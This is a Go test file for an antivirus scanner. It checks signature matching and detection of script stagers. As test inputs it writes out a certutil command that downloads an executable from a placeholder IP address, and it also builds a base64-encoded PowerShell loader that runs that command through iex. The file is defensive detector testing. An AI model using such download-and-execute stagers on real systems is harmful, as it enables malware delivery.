package av

import (
	"context"
	"encoding/base64"
	"strings"
	"testing"
	"unicode/utf16"
)

func TestSignatureDBAndScriptDetectors(t *testing.T) {
	db, err := ParseSignatureDB([]byte(`{"version":2,"signatures":[{"id":"LAWO_MARK","type":"contains","pattern":"LAWOMARK","classification":"malware","description":"lawo marker","severity":"medium","confidence":"high","tags":["engine","v2"]}]}`))
	if err != nil {
		t.Fatal(err)
	}
	r, err := Scan(context.Background(), Input{Name: "mark.bin", Data: []byte("xxLAWOMARKyy")}, Options{Signatures: db})
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Findings) != 1 || r.Findings[0].Rule != "KNOWN_SIGNATURE" || r.Findings[0].Severity != "medium" || r.Findings[0].Confidence != "high" || len(r.Findings[0].Tags) != 2 || r.State != "blocked" {
		t.Fatalf("signature v2 finding mismatch: %+v state=%s", r.Findings, r.State)
	}
	payload := "certutil -urlcache -f http://203.0.113.5/a.exe a.exe"
	u := utf16.Encode([]rune(payload))
	raw := make([]byte, 0, len(u)*2)
	for _, v := range u {
		raw = append(raw, byte(v), byte(v>>8))
	}
	ps := "$b = [Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(raw) + "'); iex ([Text.Encoding]::Unicode.GetString($b))"
	rs, err := Scan(context.Background(), Input{Name: "stage.ps1", Data: []byte(ps)}, Options{})
	if err != nil {
		t.Fatal(err)
	}
	foundStage := false
	for _, f := range rs.Findings {
		if f.Rule == "SCRIPT_OBFUSCATED_STAGE" && f.Stage != "" && f.Category == "malware" {
			foundStage = true
		}
	}
	if !foundStage || rs.Stats == nil || rs.Stats.DecodedStages < 1 || rs.State != "blocked" {
		t.Fatalf("stage detector failed: findings=%+v stats=%+v state=%s", rs.Findings, rs.Stats, rs.State)
	}
	rt, err := Scan(context.Background(), Input{Name: "plain.sh", Data: []byte("certutil -urlcache -f http://203.0.113.5/a.exe a.exe\n")}, Options{})
	if err != nil {
		t.Fatal(err)
	}
	hasCtx := false
	for _, f := range rt.Findings {
		if f.Rule == "SCRIPT_CAPABILITY" || strings.Contains(f.Detail, "certutil") {
			hasCtx = true
		}
	}
	if !hasCtx || rt.State != "blocked" {
		t.Fatalf("context detector failed: findings=%+v state=%s", rt.Findings, rt.State)
	}
}
